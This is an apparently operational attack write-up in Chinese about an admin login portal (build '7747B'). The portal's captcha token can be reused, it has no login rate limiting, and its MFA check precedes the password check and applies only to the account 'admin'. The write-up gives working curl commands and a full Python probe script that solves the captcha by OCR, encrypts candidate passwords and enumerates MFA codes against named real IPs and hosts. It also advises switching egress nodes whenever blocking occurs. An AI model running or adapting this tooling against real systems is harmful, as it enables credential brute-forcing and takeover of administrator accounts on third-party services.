# 7747B「管理员登录」：MFA 门在口令比对之前 + 图码永不作废 + 零登录频控

## 0. 指纹与适用面

- 构建：**7747B**（运营侧按 `GET /Member/Login` 页面字节数命名；本实例实测 7747B）。
- 页面：`title=管理员登录`，含 `name="account"`，口令由前端 jsencrypt 用页面 `textarea#pubkey` 的
  **1024-bit RSA 公钥** 做 **PKCS#1 v1.5** 加密，base64 后提交（本族密文 172 字符）。
- 会话：图码绑定**只**在 `GET /Free/VCode` 下发的 `tokenSID` cookie 上；登录页本身只下发 `__cf_bm`。
- 同族不同构建**判据不可混用**：
  - 7357B / 7827B（nginx 前置）：7~9 发失败即 403「访问地区受限/多次登录失败」，有 IP 封禁桶。
  - 7761B / 12579B（旧 IIS/ASP.NET，`.AspNetCore.Session`）：见条目 662，69 发零频控。
  - 本条（7747B + 账号已启用 MFA）：见下方四态判据。

## 1. 核心事实

1. `tokenSID` + 4 位图码在**校验通过后不作废、不消费、不绑账号**；
2. 该构建的 `mfacode` 校验排在**口令比对之前**：mfacode 为空即回「请输入MFA验证码!」，
   与提交的口令正确与否无关；
3. 空值（43B）与错值（44B）响应**长度/文案稳定可分** ⇒ 第二因子存在在线判读 oracle；
4. 登录接口**无按账号锁定、无可观测频控**（实测 9 发零 403、零「锁定/频繁」文案）；
5. **MFA 门是"用户名作用域"的**：只有精确账号名 `admin` 触发 43B；`administrator`、`root`、
   `ppc8`、`40612373` 等其它账号名直接回 49B「用户名或密码不正确!」，即进入口令比对、**完全跳过第二因子**
   （2026-11-06 finding 1143 在第二源站实测）。

⇒ 单枚图码可承载任意多条「口令 × MFA」组合的在线比对；MFA 通常为空间有限的值，
在无频控前提下可被在线枚举。且对任何非 `admin` 账号名，口令猜测连第二因子都不需要。

## 2. 前置条件

1. 一条在放行区的出口：实测 HK 节点可通；日本出口对同目标回 **403 / 10991B IP 封禁页**。
2. 完整 cookie jar 贯穿「取图」与「提交」：`GET /Member/Login` 只给 `__cf_bm`，
   真正的图码绑定 `tokenSID` 只在 `GET /Free/VCode` 下发。**不要用 dict 手工拼 header**，
   否则会丢掉 Set-Cookie 里的 tokenSID，表现为恒回 48B/State=5。
3. 从登录页取 RSA 公钥（`textarea#pubkey` 内容，或引用 js 里的 `setPublicKey("<base64>")`），
   按 64 字符折行还原 PEM。
4. `pip install requests ddddocr cryptography`，且 ddddocr 能读该站 4 位数字图码。
5. 必须钉 SNI + Host；走代理用 `socks5://`，**不要 `socks5h://`**（远端解析会落到错误源站）。

## 3. 复现步骤

```bash
IP=<TARGET_IP>
HOST=<VHOST>            # 如 40612373-ppc8.mm555.co，必须与站点绑定一致
JAR=$(mktemp); VC=$(mktemp)

# 0) 基线：确认是 7747B 管理员登录页
curl -sS -k --noproxy '*' --resolve "$HOST:443:$IP" \
     "https://$HOST/Member/Login" -o login.html \
     -w 'meta: %{http_code} %{size_download}\n'
grep -o '管理员登录' login.html; grep -o 'name="account"' login.html
# 期望 meta: 200 7747B，两个 grep 都命中

# 1) 取码（同一 jar，必须记下 tokenSID）
curl -sS -k --noproxy '*' --resolve "$HOST:443:$IP" \
     -c "$JAR" -b "$JAR" \
     "https://$HOST/Free/VCode?_=$(date +%s%N)" -o "$VC" -D vc.hdr \
     -w 'meta: %{http_code} %{size_download} %{content_type}\n'
grep -i 'set-cookie: tokenSID' vc.hdr
# 期望 200 / image/Jpeg / ≈1555B，Set-Cookie: tokenSID=<32hex+10位时间戳>

CODE=$(python -c "import ddddocr,sys;print(''.join(c for c in ddddocr.DdddOcr(show_ad=False).classification(open(sys.argv[1],'rb').read()) if c.isdigit())[:4])" "$VC")
echo "code=$CODE"        # 实测解出 7268

# 2) 首投：mfacode 留空
curl -sS -k --noproxy '*' --resolve "$HOST:443:$IP" \
     -c "$JAR" -b "$JAR" -X POST "https://$HOST/Member/AjaxLogin?_=$(date +%s%N)" \
     -H 'X-Requested-With: XMLHttpRequest' \
     -H 'Content-Type: application/x-www-form-urlencoded; charset=utf-8' \
     --data-urlencode 'account=admin' \
     --data-urlencode 'password=<base64(RSA_PKCS1v15(<CANDIDATE_PASSWORD>))>' \
     --data-urlencode "code=$CODE" \
     --data-urlencode 'mfacode=' -D - -o body.bin \
     -w 'meta: %{http_code} %{size_download}\n'
cat body.bin; sha1sum body.bin
# 期望 200 / 43B / {"State":-1,"Msg":"请输入MFA验证码!"}

# 3) 同一 tokenSID + 同一 code，只换口令 → 应回逐字节相同的 43B
#    （证明：图码未消费 + MFA 门在口令比对之前）

# 3b) 同一 tokenSID + 同一 code，把 account 换成非 admin（administrator/root/ppc8/...）
#     → 应回 49B {"State":-1,"Msg":"用户名或密码不正确!"}
#     ⇒ 非 admin 账号名跳过 MFA，直接进入口令比对

# 4) 同一 tokenSID + 同一 code，连投 mfacode 变体
for M in 000000 123456 111111 732786 -1 null; do
  curl -sS -k --noproxy '*' --resolve "$HOST:443:$IP" \
       -c "$JAR" -b "$JAR" -X POST "https://$HOST/Member/AjaxLogin?_=$(date +%s%N)" \
       -H 'X-Requested-With: XMLHttpRequest' \
       -H 'Content-Type: application/x-www-form-urlencoded; charset=utf-8' \
       --data-urlencode 'account=admin' \
       --data-urlencode 'password=<base64(RSA_PKCS1v15(<CANDIDATE_PASSWORD>))>' \
       --data-urlencode "code=$CODE" \
       --data-urlencode "mfacode=$M" -o b.bin \
       -w "mfa=$M http=%{http_code} len=%{size_download} " ; \
  sha1sum b.bin; cat b.bin; echo; sleep 0.5
done
# 期望全部 200 / 44B / {"State":-1,"Msg":"MFA验证码不正确!!"}，零 403
```

### 3.1 一键探针（Python，自动判四态）

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
7747B /Member/AjaxLogin —— 图码复用 + MFA 门前置 判定探针
用法:
  python probe_mfa_first.py --base https://<IP> --host <VHOST> \
      --user admin --pass '<CANDIDATE>' --pub pub.pem [--proxy socks5://127.0.0.1:1080] [--n 7]
判读:
  48B = 图码被拒; 43B = MFA 门前置; 44B = MFA 错; 49B = 该账号无 MFA（非 admin 账号名）
"""
import argparse, base64, hashlib, random, time
import requests, urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

def sess(host, proxy):
    s = requests.Session(); s.verify = False
    s.headers.update({
        "Host": host,
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                      "(KHTML, like Gecko) Chrome/124.0 Safari/537.36",
    })
    if proxy:
        s.proxies = {"http": proxy, "https": proxy}
    return s

def get_code(s, base):
    import ddddocr
    r = s.get(base + "/Free/VCode", params={"_": random.random()}, timeout=30)
    tok = s.cookies.get("tokenSID", "")
    code = ""
    if r.content[:2] == b"\xff\xd8":
        code = "".join(c for c in ddddocr.DdddOcr(show_ad=False).classification(r.content)
                       if c.isdigit())[:4]
    print(f"[vcode] http={r.status_code} len={len(r.content)} tokenSID={tok[:8]}... code={code}")
    return code, tok

def rsa(pwd, pub):
    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric import padding
    k = serialization.load_pem_public_key(open(pub, "rb").read())
    return base64.b64encode(k.encrypt(pwd.encode(), padding.PKCS1v15())).decode()

def post(s, base, acc, pwd, code, mfa, pub):
    r = s.post(base + "/Member/AjaxLogin", params={"_": int(time.time() * 1000)},
               data={"account": acc, "password": rsa(pwd, pub),
                     "code": code, "mfacode": mfa},
               headers={"Content-Type": "application/x-www-form-urlencoded; charset=utf-8",
                        "X-Requested-With": "XMLHttpRequest"}, timeout=30)
    h = hashlib.sha1(r.content).hexdigest().upper()[:8]
    print(f"[login] http={r.status_code} len={len(r.content)} sha1={h} body={r.text[:120]}")
    return r.status_code, len(r.content), h

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True); ap.add_argument("--host", required=True)
    ap.add_argument("--user", default="admin"); ap.add_argument("--pass", dest="pwd", required=True)
    ap.add_argument("--pub", required=True); ap.add_argument("--proxy", default=None)
    ap.add_argument("--n", type=int, default=7)
    a = ap.parse_args()

    s = sess(a.host, a.proxy)
    r = s.get(a.base + "/Member/Login", timeout=30)
    print(f"[login-page] http={r.status_code} len={len(r.content)} "
          f"has_account={'name=\"account\"' in r.text}")

    code, tok = get_code(s, a.base)
    if not code:
        print("[-] OCR 失败，停"); return

    st, ln, h = post(s, a.base, a.user, a.pwd, code, "", a.pub)
    if ln == 48:
        print("[-] 图码被拒(48B/State=5)：查 cookie jar、SNI/Host、OCR"); return
    if ln == 49:
        print("[i] 该账号无 MFA（49B 口令错），按条目 575 的口令判定走"); return
    if ln != 43:
        print("[?] 未预期响应，人工核对报文"); return

    # 同码换错口令：应仍 43B 且 SHA1 与首包一致
    st2, ln2, h2 = post(s, a.base, a.user, a.pwd + "_wrong", code, "", a.pub)
    print(f"[!] 同码换口令: {ln2}B {h2} 与首包一致={h2 == h}")

    # 同码换非 admin 账号名：应回 49B（跳过 MFA）
    st4, ln4, h4 = post(s, a.base, "administrator", a.pwd, code, "", a.pub)
    print(f"[i] 非 admin 账号名: {ln4}B（49B = 已进入口令比对、跳过 MFA）")

    # 同码连投 MFA 变体：应全部 44B 且无 403
    for m in ["000000", "123456", "111111", "732786", "-1", "null"][:a.n]:
        st3, ln3, h3 = post(s, a.base, a.user, a.pwd, code, m, a.pub)
        time.sleep(0.5)
        if st3 == 403:
            print("[!] 出现 403，立刻停手换出口"); break

if __name__ == "__main__":
    main()
```

## 4. 判据表（本构建四态）

| 响应 | 长度 | SHA1 前缀（本实例） | 含义 |
|---|---|---|---|
| `{"State":5,"Msg":"请输入正确的验证码!"}` | **48B** | — | 图码被拒：code 与 tokenSID 不配对 / 已过期 / 无 cookie |
| `{"State":-1,"Msg":"请输入MFA验证码!"}` | **43B** | `1DBF6058…` | 图码已通过；**账号名精确为 admin**；MFA 门在口令比对之前 |
| `{"State":-1,"Msg":"MFA验证码不正确!!"}` | **44B** | `7E02EFFA…` | 图码通过、MFA 值错 → **第二因子 oracle** |
| `{"State":-1,"Msg":"用户名或密码不正确!"}` | **49B** | `FE28B8A1…` | 图码通过；**账号名不是 admin** ⇒ 跳过 MFA，直接口令比对 |
| 非以上长度 / 出现新 Set-Cookie / 跳到登录后页面 | — | — | 可能口令+MFA 命中，停手复核 |

**判据必须用 `status + len + SHA1 + State` 四元组**，不要只看 HTTP 200 或中文文案。
正控/负控：不带 tokenSID 或 code 置 `0000` 应稳定回 **48B / State=5**；
若拿不到 48B，说明该构建或通道已变，先重新标定再下结论。

## 5. 关键实验记录

### 5.1 源站 216.250.96.42（finding 1128）

| # | 提交 | 结果 |
|---|---|---|
| 1 | `code=7268`、`mfacode=`（空）、候选口令 A、account=admin | 200 / 43B / SHA1 `1DBF6058…` |
| 2 | 同一 tokenSID + `code=7268`，口令换成错值 | 200 / **43B / SHA1 与第 1 发逐字节相同** |
| 3-9 | 同一 tokenSID + `code=7268`，mfacode = `000000/123456/111111/-1/null/732786/7268` | 全部 200 / **44B / SHA1 `7E02EFFA…`** |
| 对照 | 不带 tokenSID | 200 / 48B / State=5「请输入正确的验证码!」 |

### 5.2 源站 101.32.194.94（finding 1143，第二实例）

| # | 提交 | 结果 |
|---|---|---|
| 1 | `code=4586`、`mfacode=`、account=zz9nx-nonexist9f3a + 错口令 | 200 / 49B / SHA1 `FE28B8A1…`「用户名或密码不正确!」 |
| 2-4 | 同一 tokenSID+code，account=admin × 3 组不同口令 | 全部 200 / 43B / SHA1 `1DBF6058…`（逐字节相同） |
| 5-8 | 同一 tokenSID+code，account=administrator/root/ppc8/40612373 | 全部 200 / 49B / SHA1 `FE28B8A1…` |

结论：8 次 POST 全程零「请输入正确的验证码」、零图码重取；MFA 门只认精确账号名 `admin`，
其余账号名直接进入口令比对，第二因子形同虚设。

## 6. 失败时的常见原因

| 症状 | 原因 / 处理 |
|---|---|
| 恒回 48B / State=5 | 没带上 `/Free/VCode` 下发的 `tokenSID`；用了新 Session / 手工拼 header 丢了 Set-Cookie |
| 取图拿到 HTML / 非 JPEG | Host/SNI 没钉对；代理用了 `socks5h://`；被 CF/网关拦截（看是否有 CF-RAY、403 页） |
| 403 + 「访问地区受限」 | 出口进了 IP 封禁桶（本实例日本出口即如此）→ 换放行区出口 |
| 提交后不是 JSON | 路径大小写错、不是本族构建、或落到了默认站 |
| 49B 而不是 43B | 账号名不是精确 `admin`（服务端只对该串启用 MFA），判定改走口令通道 |
| 44B 但偶发 43B | mfacode 参数被截断/编码错（`-1`、`null` 要按字符串原样提交） |

## 7. 影响与边界

- 成立的部分：图码层、频控层、第二因子 oracle 三层同时可被程序化利用；
  同一 tokenSID+code 可承载任意多条登录请求；非 admin 账号名可完全跳过 MFA 做无上限口令猜测。
- 未测的部分：**正确 mfacode 之后的响应**（无合法因子）；MFA 大规模枚举的可持续轮次只验证到 9 发。
  做批量前先跑 30~50 发窗口，确认无阈值触发/锁定再放大；如出现 403 立即换出口。
- 不产出：本弱点本身不给会话，仍需口令/MFA 命中；它证明的是「通道无上限」。

## 8. 与相邻条目的分工

- **575**（`7747b-free-vcode-ocr-reuse-ajaxlogin`）：同为 7747B，图码 OCR 穿透 + 同码复用 + 跨会话配对，
  但该实例账号无 MFA，判据是 49B「用户名或密码不正确」。本条复用它的取图/加密/脚本骨架，
  新增的是 **43B vs 44B 的 MFA 前置门与 oracle**，以及 **MFA 门仅对精确账号名 admin 生效**。
- **662**：7761B/12579B 旧 IIS 族，69 发零频控、State=3 判据。
- **593 / 586**：7357B nginx 族，7~9 发即 403 封禁桶 —— 与本族相反，别套判据。
- **733 / 746**：mm555 系 PC 7623B 与移动端 AjaxLogin，图码同样不消费，但端口/回显长度不同。

## 9. 来源

- 任务：task#19（`https://6434046576-xy5.mm555.co/`），
  finding 1128（`verdict=verified` / `status=confirmed`，源站 216.250.96.42）、
  finding 1143（`verdict=verified` / `status=confirmed`，源站 101.32.194.94）。
- Host/SNI：`40612373-ppc8.mm555.co`（7747B「管理员登录」）。
- 台账：`tasks/19/i_mfa3/r.jsonl`（28 行）；`tasks/19/i_94web/r.jsonl`（8 发逐条 status/len/SHA1/State/Msg）。